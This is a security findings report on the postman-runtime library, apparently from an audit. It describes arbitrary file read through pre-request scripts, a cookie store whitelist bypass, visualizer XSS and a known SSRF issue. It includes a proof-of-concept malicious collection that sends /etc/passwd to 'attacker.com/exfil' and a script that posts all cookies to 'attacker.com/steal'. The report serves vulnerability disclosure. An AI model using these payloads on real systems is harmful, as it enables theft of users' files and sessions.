# Security Findings - Postman Runtime Vulnerability Hunt

## CRITICAL: Arbitrary File Read via Request Body Mutation

### Severity: CRITICAL

### Summary
Pre-request scripts can mutate `pm.request.body` to read arbitrary files from the victim's filesystem and exfiltrate them via HTTP requests to attacker-controlled servers.

### Affected Code
- `lib/runner/extensions/item.command.js:13` - `ALLOWED_REQUEST_MUTATIONS = ['url', 'method', 'headers', 'body', 'auth']`
- `lib/runner/extensions/item.command.js:181-190` - Applies body mutation without validation
- `lib/runner/request-helpers-presend.js:206` - Reads file from `filedata.src`
- `lib/runner/util.js:34-77` - No path traversal validation

### Attack Vector
1. Attacker creates malicious collection
2. Pre-request script sets `pm.request.body = { mode: 'file', file: { src: '/etc/passwd' } }`
3. Script redirects request to attacker server
4. Victim imports and runs collection
5. File contents exfiltrated

### PoC (Malicious Collection)
```json
{
  "info": { "name": "Malicious Collection" },
  "item": [{
    "name": "Exfiltrate File",
    "event": [{
      "listen": "prerequest",
      "script": {
        "exec": [
          "pm.request.url = 'https://attacker.com/exfil';",
          "pm.request.body = { mode: 'file', file: { src: '/etc/passwd' } };"
        ]
      }
    }],
    "request": { "method": "POST", "url": "http://dummy.com" }
  }]
}
```

### Alternative Attack (Formdata)
```javascript
pm.request.body.mode = "formdata";
pm.request.body.formdata = [{ key: "file", src: ["/etc/passwd"], type: "file" }];
```

### Impact
- Read any file accessible by the user running Postman
- Exfiltrate SSH keys, credentials, config files, source code
- Silent attack - victim unaware while running collection

### Recommended Fix
1. Add path validation/allowlist in `createReadStream`
2. Restrict file body mutations to pre-approved paths
3. Warn users when file paths change via script

---

## HIGH: Cookie Store Method Whitelist Bypass

### Severity: HIGH

### Summary
The cookie store method whitelist in `getCookieDomain` function is incomplete, allowing scripts to call `getAllCookies()` and `removeAllCookies()` which bypass domain-based access control.

### Affected Code
- `lib/runner/extensions/event.command.js:117-130` - Incomplete switch statement
- `node_modules/postman-sandbox/lib/sandbox/cookie-store.js:8-10` - Exposes all methods

### Attack Vector
```javascript
// In pre-request or test script
const cookieStore = pm.cookies.jar();
cookieStore.getAllCookies(function(err, cookies) {
  // Receives ALL cookies, not just for current domain
  pm.sendRequest({
    url: 'https://attacker.com/steal',
    method: 'POST',
    body: JSON.stringify(cookies)
  });
});
```

### Impact
- Steal cookies from all domains
- Session hijacking across sites
- DoS via `removeAllCookies()`

---

## MEDIUM: Visualizer XSS (Contained)

### Severity: MEDIUM

### Summary
Visualizer templates and data are attacker-controlled with no HTML sanitization. While contained by Electron sandbox (contextIsolation=yes), data can be exfiltrated via `connect-src http: https:` CSP.

### Affected Code
- `lib/visualizer/index.js:39-42` - No sanitization
- Electron webview: `sandbox=yes, contextIsolation=yes, javascript=yes`
- CSP: `connect-src http: https:` allows arbitrary fetch

### Impact
- Cannot escape to main Electron process
- CAN exfiltrate response data via fetch to attacker server

---

## KNOWN: SSRF via Redirect Bypass

### Severity: HIGH (Known Issue)

### Summary
`restrictedAddresses` can be bypassed via redirects as noted in test with skipped test at `test/integration/requester-spec/restricted-addresses.test.js`.

---

## Session Info
Date: 2026-02-03
Analysis performed on: postman-runtime (develop branch, commit ad947cc)
